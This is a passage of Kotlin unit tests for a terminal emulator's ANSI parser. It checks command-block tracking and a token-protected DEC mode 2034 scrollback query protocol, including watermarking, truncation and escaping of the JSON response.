        assertFalse(buffer.isAlternateBuffer)

        // Soft-wrapped rows rejoin into one continuous line without a hard newline
        val rejoined = TerminalTextExtractor.extractText(
            buffer,
            ExtractionScope.LastCommandOutput,
            ExtractionOptions(joinSoftWrappedRows = true)
        )
        assertTrue(
            "Soft-wrapped rows should be rejoined into single string",
            rejoined.contains("A".repeat(40) + "B".repeat(20))
        )

        // Nested prompt without D marks prior block superseded
        parser.processString("\u001b]133;A\u0007")
        parser.processString("\u001b]133;B\u0007interrupted command")
        parser.processString("\u001b]133;A\u0007") // Next prompt without 133;D
        val updatedBlocks = buffer.oscState.commandBlocks
        val supersededBlock = updatedBlocks.firstOrNull { it.cmdline == null && it.finished && it.superseded }
        assertNotNull("Nested incomplete prompt must mark block superseded", supersededBlock)
    }

    // =========================================================================
    // PHASE 13: DEC MODE 2034 (SBQUERY) PROTOCOL
    // =========================================================================

    @Test
    fun testDecMode2034ProtocolAndTokenLifecycle() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        var responseOutput: String? = null
        val parser = AnsiParser(
            buffer = buffer,
            onResponseNeeded = { bytes -> responseOutput = String(bytes, Charsets.UTF_8) }
        )

        // 1. DECRQM before enable answers reset (2)
        parser.processString("\u001b[?2034\$p")
        assertEquals("\u001b[?2034;2\$y", responseOutput)

        // 2. Enable DEC mode 2034: CSI ? 2034 h
        responseOutput = null
        parser.processString("\u001b[?2034h")
        assertNotNull("Enable must send DCS response", responseOutput)
        assertTrue(responseOutput!!.startsWith("\u001bP>2034;1b"))
        assertTrue(responseOutput!!.endsWith("\u001b\\"))

        // Extract 4-part token
        val tokenPayload = responseOutput!!.removePrefix("\u001bP>2034;1b").removeSuffix("\u001b\\")
        val tokens = tokenPayload.split(';').map { it.toInt() }
        assertEquals(4, tokens.size)
        tokens.forEach { t -> assertTrue("Token part must be 0..65534", t in 0..65534) }

        // DECRQM after enable answers set (1)
        responseOutput = null
        parser.processString("\u001b[?2034\$p")
        assertEquals("\u001b[?2034;1\$y", responseOutput)

        // Add a completed command block
        parser.processString("\u001b]133;A\u0007")
        parser.processString("\u001b]133;B\u0007")
        parser.processString("\u001b]133;C;cmdline=uname%20-a\u0007Linux 6.1\r\n")
        parser.processString("\u001b]133;D;0\u0007")

        // 3. Query command block: CSI > 1 ; 0 ; T1 ; T2 ; T3 ; T4 b
        responseOutput = null
        parser.processString("\u001b[>1;0;${tokens[0]};${tokens[1]};${tokens[2]};${tokens[3]}b")
        assertNotNull(responseOutput)
        assertTrue("Valid query must respond with DCS > 1 b {json}", responseOutput!!.startsWith("\u001bP>1b{"))
        assertTrue(responseOutput!!.contains("\"version\":1"))
        assertTrue(responseOutput!!.contains("uname -a"))

        // 4. Missing token (<6 params) returns CSI > 2 b
        responseOutput = null
        parser.processString("\u001b[>1;0b")
        assertEquals("\u001b[>2b", responseOutput)

        // 5. Wrong token returns CSI > 3 b
        responseOutput = null
        parser.processString("\u001b[>1;0;0;0;0;0b")
        assertEquals("\u001b[>3b", responseOutput)

        // 6. Token part >= 65535 or 20 digits returns CSI > 3 b
        responseOutput = null
        parser.processString("\u001b[>1;0;99999999999999999999;0;0;0b")
        assertEquals("\u001b[>3b", responseOutput)

        // 7. Disable: CSI ? 2034 l
        responseOutput = null
        parser.processString("\u001b[?2034l")
        assertFalse(buffer.oscState.isSbqueryEnabled)

        // Query while disabled returns CSI > 0 b
        responseOutput = null
        parser.processString("\u001b[>1;0;${tokens[0]};${tokens[1]};${tokens[2]};${tokens[3]}b")
        assertEquals("\u001b[>0b", responseOutput)

        // 8. Re-enable generates new token; old token returns CSI > 3 b
        responseOutput = null
        parser.processString("\u001b[?2034h")
        responseOutput = null
        parser.processString("\u001b[>1;0;${tokens[0]};${tokens[1]};${tokens[2]};${tokens[3]}b")
        assertEquals("Old token must fail with > 3 b", "\u001b[>3b", responseOutput)
    }

    @Test
    fun testDecMode2034WatermarkAndEscapingAndTruncation() {
        val buffer = TerminalBuffer(cols = 80, rows = 24)
        var responseOutput: String? = null
        val parser = AnsiParser(
            buffer = buffer,
            onResponseNeeded = { bytes -> responseOutput = String(bytes, Charsets.UTF_8) }
        )

        // 1. Block started BEFORE mode enable
        parser.processString("\u001b]133;A\u0007")
        parser.processString("\u001b]133;B\u0007")
        parser.processString("\u001b]133;C;cmdline=secret_old_command\u0007")
        parser.processString("\u001b]133;D;0\u0007")

        // 2. Enable mode 2034
        parser.processString("\u001b[?2034h")
        val tokenPayload = responseOutput!!.removePrefix("\u001bP>2034;1b").removeSuffix("\u001b\\")
        val tokens = tokenPayload.split(';').map { it.toInt() }

        // 3. Block started AFTER enable with percent-encoded ESC in command and >4096-byte command
        val longCmd = "echo%20%1b%5b31m" + "x".repeat(5000)
        parser.processString("\u001b]133;A\u0007")
        parser.processString("\u001b]133;B\u0007")
        parser.processString("\u001b]133;C;cmdline_url=$longCmd\u0007")
        parser.processString("Output with \u001b[31mRed\u001b[0m\r\n")
        parser.processString("\u001b]133;D\u0007") // exitCode is null

        // Query completed block
        responseOutput = null
        parser.processString("\u001b[>1;0;${tokens[0]};${tokens[1]};${tokens[2]};${tokens[3]}b")
        assertNotNull(responseOutput)

        // Watermark: secret_old_command must NOT appear
        assertFalse("Watermark must hide blocks started before enable", responseOutput!!.contains("secret_old_command"))

        // Command must be truncated with ellipsis '…'
        assertTrue("Overlong command must end with ellipsis", responseOutput!!.contains("\u2026"))

        // Raw ESC (0x1b) must never appear unescaped in the JSON DCS payload
        val dcsBody = responseOutput!!.removePrefix("\u001bP>1b").removeSuffix("\u001b\\")
        assertFalse("DCS body must not contain raw ESC", dcsBody.contains('\u001b'))
        assertTrue("DCS body must contain escaped \\u001b", dcsBody.contains("\\u001b"))

        // exitCode was omitted, so it must serialize as -1 in JSON
        assertTrue("Omitted exitCode must serialize as -1", responseOutput!!.contains("\"exitCode\":-1"))
    }
}
